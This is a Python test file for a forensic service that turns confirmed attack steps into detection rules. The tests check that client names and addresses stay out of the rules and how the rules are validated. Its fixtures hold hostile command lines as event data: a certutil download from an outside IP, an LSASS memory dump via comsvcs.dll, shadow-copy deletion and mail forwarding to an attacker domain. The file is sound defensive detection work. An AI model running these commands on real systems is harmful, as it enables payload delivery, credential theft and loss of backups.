"""Rules proposed from a confirmed attack: what they are made of, what they must never carry, how they are tried."""

from __future__ import annotations

import json
from typing import Any

import pytest
from django.test import Client

from services.analysis.attackrules import clean, propose, variations
from services.analysis.attackrules.shapes import read
from services.analysis.attackrules.words import Names, private_in
from services.store.rules import rule_problem

HDR = {"HTTP_X_FORENSIC_CLIENT": "1"}
T0 = 1_788_000_000_000
HOST = "NVN-SRV-01.norvane.example"
SYSTEM32 = "C:\\Windows\\System32\\"
# what the case knows; "Kestrelholm" below is a client name it does not know
NAMES = [HOST, "NVN-SRV-01", "norvane.example", "norvane", "NORVANE\\h.oster", "h.oster"]
PRIVATE = ("norvane", "nvn", "oster", "kestrelholm", "203.0.113", "evil-cdn")


def started(i: int, line: str, image: str, parent: str = "C:\\Windows\\System32\\inetsrv\\w3wp.exe", minutes: float = 0, **more: Any) -> dict[str, Any]:
    return {"id": i, "ts": T0 + int(minutes * 60_000), "eventId": 1, "provider": "Microsoft-Windows-Sysmon", "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": HOST, "user": "NORVANE\\h.oster", "image": image, "commandLine": line, "parentImage": parent, **more}  # fmt: skip


CERTUTIL = started(
    1, "certutil.exe -urlcache -split -f http://203.0.113.7/kestrelholm.exe C:\\ProgramData\\Norvane\\kestrelholm.exe", SYSTEM32 + "certutil.exe"
)
LSASS = started(
    2,
    "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 612 C:\\ProgramData\\Norvane\\nvn-srv-01.dmp full",
    SYSTEM32 + "rundll32.exe",
    minutes=6,
)
SHADOWS = started(3, "vssadmin.exe delete shadows /all /quiet", SYSTEM32 + "vssadmin.exe", minutes=11)


def step(row: dict[str, Any], **more: Any) -> dict[str, Any]:
    return {"id": f"event:{row['id']}", "title": "", "phase": None, "confirmed": True, "findings": [], "attack": [], "rows": [row], **more}


@pytest.fixture(scope="module")
def built() -> dict[str, Any]:
    return propose.build({"names": NAMES, "steps": [step(CERTUTIL, attack=["T1105"]), step(LSASS), step(SHADOWS)]})


def test_the_missed_steps_give_rules_that_pass_every_test(built):
    assert built["proposals"]
    for p in built["proposals"]:
        assert rule_problem(p["rule"]) is None
        assert p["tests"]["problems"] == []
        assert "from-case" in p["rule"]["tags"]
        original = p["tests"]["variations"][0]
        assert original["group"] == "original" and original["seen"]
        assert all(v["seen"] for v in p["tests"]["variations"] if v["group"] in ("elsewhere", "written"))
        assert p["tests"]["clean"]["tested"] and p["tests"]["clean"]["machines"] == 0
    assert any("certutil.exe" in p["yaml"] for p in built["proposals"])
    assert built["reference"]["machines"] == 7


def test_no_name_host_address_or_unknown_word_reaches_a_rule(built):
    for p in built["proposals"]:
        text = json.dumps(p["rule"]).lower()
        assert [w for w in PRIVATE if w in text] == []
    withheld = {w["value"].lower(): w["why"] for p in built["proposals"] for w in p["withheld"]}
    assert withheld.get("kestrelholm.exe") == "unknown"
    assert withheld.get("nvn-srv-01.dmp") == "name"


def test_a_name_that_is_a_public_word_is_refused_when_the_case_holds_it():
    row = started(9, "whoami.exe /mimikatz", SYSTEM32 + "whoami.exe")
    assert any("mimikatz" in a.label for a in read(row, Names([])).atoms)
    shape = read(row, Names(["mimikatz"]))
    assert not any("mimikatz" in json.dumps(a.cond) for a in shape.atoms)
    assert [w.why for w in shape.withheld if w.value == "mimikatz"] == ["name"]


@pytest.mark.parametrize(
    ("where", "held"),
    [
        ({"commandLine|contains": "norvane-tool"}, "norvane"),
        ({"any_of": [{"computer": "x"}, {"not": {"computer|endswith": "nvn-srv-01"}}]}, "nvn-srv-01"),
        ({"destinationIp": "203.0.113.7"}, "203.0.113.7"),
        ({"commandLine|contains": "https://evil-cdn.example/a"}, "https://evil-cdn.example/a"),
        ({"user": "S-1-5-21-1004336348-1177238915"}, "S-1-5-21-1004336348"),
        ({"upn": "h.k@somewhere.example"}, "h.k@somewhere.example"),
    ],
)
def test_private_in_finds_what_names_a_client(where, held):
    assert any(held in h for h in private_in({"where": where}, Names(NAMES)))


def test_private_in_reads_the_steps_of_a_sequence_and_the_title():
    rule = {"title": "Attack on Norvane", "sequence": {"by": ["computer"], "steps": [{"name": "one", "where": {"image|endswith": "\\h.oster.exe"}}]}}
    held = private_in(rule, Names(NAMES))
    assert "norvane" in held and any("oster" in h for h in held)
    assert private_in({"title": "Administrator logs on", "where": {"image|endswith": "\\net.exe"}}, Names([*NAMES, "Administrator"])) == []


def test_a_step_a_rule_flagged_gives_none_and_a_low_one_does():
    loud = step(CERTUTIL, findings=[{"ruleId": "x", "title": "Download by certutil", "severity": "high"}])
    quiet = step(SHADOWS, findings=[{"ruleId": "y", "title": "Program", "severity": "low"}])
    out = propose.build({"names": NAMES, "steps": [loud, quiet]})
    assert [(d["step"], d["by"]) for d in out["detected"]] == [("event:1", ["Download by certutil"])]
    records = [p for p in out["proposals"] if p["kind"] == "record"]
    assert records and all(p["why"] == "weak" and p["rows"] == [3] for p in records)


def test_what_clean_machines_do_gives_no_rule():
    row = started(1, "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule", SYSTEM32 + "svchost.exe", SYSTEM32 + "services.exe")
    out = propose.build({"names": NAMES, "steps": [step(row)]})
    assert out["proposals"] == []
    assert out["setAside"][0]["why"]


def test_a_routine_step_waits_for_the_analyst():
    out = propose.build({"names": NAMES, "steps": [step(SHADOWS, confirmed=False, routine=True)]})
    assert out["proposals"] == [] and "confirm the step" in out["setAside"][0]["why"]


def test_a_rule_has_the_same_id_whoever_the_client_is():
    other = {**CERTUTIL, "computer": "PC9.zelmark.example", "user": "ZELMARK\\k.dorn"}
    other["commandLine"] = other["commandLine"].replace("Norvane", "Zelmark").replace("203.0.113.7", "192.0.2.4")
    mine = propose.build({"names": NAMES, "steps": [step(CERTUTIL)]})["proposals"]
    theirs = propose.build({"names": ["zelmark", "k.dorn", "PC9.zelmark.example"], "steps": [step(other)]})["proposals"]
    assert [p["id"] for p in mine] == [p["id"] for p in theirs] != []


def rule(where: dict[str, Any], **more: Any) -> dict[str, Any]:
    return {"id": "t", "title": "T", "description": "d", "severity": "medium", "confidence": "low", "source": "events", "where": where, **more}


def test_retest_says_what_is_wrong_with_a_rule():
    def codes(r: dict[str, Any]) -> list[str]:
        return [p["code"] for p in propose.retest({"rule": r, "rows": [CERTUTIL], "names": NAMES})["problems"]]

    assert codes(rule({"eventId|in": [1, 4688], "commandLine|contains": ["-urlcache", "/urlcache"]})) == []
    # Security logs the same start under another event
    assert codes(rule({"eventId": 1, "commandLine|contains": ["-urlcache", "/urlcache"]})) == ["tied"]
    assert codes(rule({"eventId": 1, "image|endswith": "\\mshta.exe"})) == ["misses-attack"]
    assert "clean" in codes(rule({"eventId|in": [1, 4688]}))
    # the client's folder: it holds a name, and misses the same attack elsewhere
    assert {"names", "tied"} <= set(codes(rule({"commandLine|contains": "ProgramData\\Norvane"})))
    assert codes(rule({"commandLine|nosuchtest": "x"})) == ["invalid"]


def test_what_the_clean_machines_cannot_say_is_not_called_clean():
    cloud = propose.try_clean(rule({"operation": "New-InboxRule"}))
    assert cloud["tested"] is False and "365" in cloud["why"]
    unlogged = propose.try_clean(rule({"eventId": 64999, "commandLine|contains": "x"}))
    assert unlogged["tested"] is False and "do not log" in unlogged["why"]


def test_steps_in_order_are_one_rule_seen_faster_and_slower():
    names = Names(NAMES)
    steps = [{"name": n, "where": {"eventId|in": [1, 4688], "image|endswith": f"\\{n}"}} for n in ("certutil.exe", "vssadmin.exe")]
    seq = rule({}, sequence={"by": ["computer"], "within": "30m", "steps": steps})
    del seq["where"]
    with propose.Bench() as bench:
        tried = {v["id"]: v["seen"] for v in propose.try_variations(bench, seq, [CERTUTIL, SHADOWS], names, {})}
    assert tried["original"] and tried["slower"] and tried["faster"]
    assert "without-1" not in tried


def test_a_sequence_no_clean_data_can_try_is_not_called_high():
    def audit(i: int, operation: str, **params: str) -> dict[str, Any]:
        data = {"Parameters": json.dumps([{"Name": k, "Value": v} for k, v in params.items()])}
        return {"id": i, "ts": T0 + i * 60_000, "operation": operation, "subjectUser": "h.oster@norvane.example", "ipAddress": "203.0.113.7", "data": data}

    rule_ = audit(1, "New-InboxRule", Name="Norvane", DeleteMessage="True", MarkAsRead="True")
    forward = audit(2, "Set-Mailbox", ForwardingSmtpAddress="smtp:x@evil-cdn.example", DeliverToMailboxAndForward="True")
    for p in propose.build({"names": NAMES, "steps": [step(rule_), step(forward)]})["proposals"]:
        assert p["tests"]["clean"]["tested"] is False
        assert (p["rule"]["severity"], p["rule"]["confidence"]) == ("medium", "low")
        assert [w for w in PRIVATE if w in json.dumps(p["rule"]).lower()] == []


def test_a_variation_never_changes_the_record_it_is_given():
    before = json.dumps(CERTUTIL, sort_keys=True)
    changed = {v.id for v in variations.VARIATIONS if (v.change(CERTUTIL, Names(NAMES)) or CERTUTIL) != CERTUTIL}
    assert json.dumps(CERTUTIL, sort_keys=True) == before
    assert len(changed) >= 6


def test_the_reference_is_shipped_and_holds_only_public_machines():
    s = clean.summary()
    assert s and s["machines"] == 7 and s["records"] > 6_000_000
    words = clean.words()
    assert {"svchost.exe", "netsvcs"} <= words
    assert not words & {"norvane", "kestrelholm"}


# --- the API ----------------------------------------------------------------------------------------


def post(path: str, body: Any):
    return Client().post(f"/api/attack-rules/{path}", data=body if isinstance(body, str) else json.dumps(body), content_type="application/json", **HDR)


def test_build_and_test_over_http():
    res = post("build", {"names": NAMES, "steps": [step(SHADOWS)]})
    assert res.status_code == 200
    p = res.json()["proposals"][0]
    again = post("test", {"rule": p["rule"], "rows": [SHADOWS], "names": NAMES})
    assert again.status_code == 200 and again.json()["problems"] == []


@pytest.mark.parametrize(
    ("path", "body"),
    [
        ("build", "{"),
        ("build", []),
        ("build", {"steps": "x"}),
        ("build", {"steps": [{"id": 1}]}),
        ("build", {"steps": [{"id": "a", "rows": {}}]}),
        ("test", {"rule": []}),
        ("test", {"rule": {"id": "x", "source": "mails"}}),
        ("test", {"rule": {"id": "x", "source": "events"}, "rows": 3}),
    ],
)
def test_a_malformed_body_is_refused(path, body):
    assert post(path, body).status_code == 400
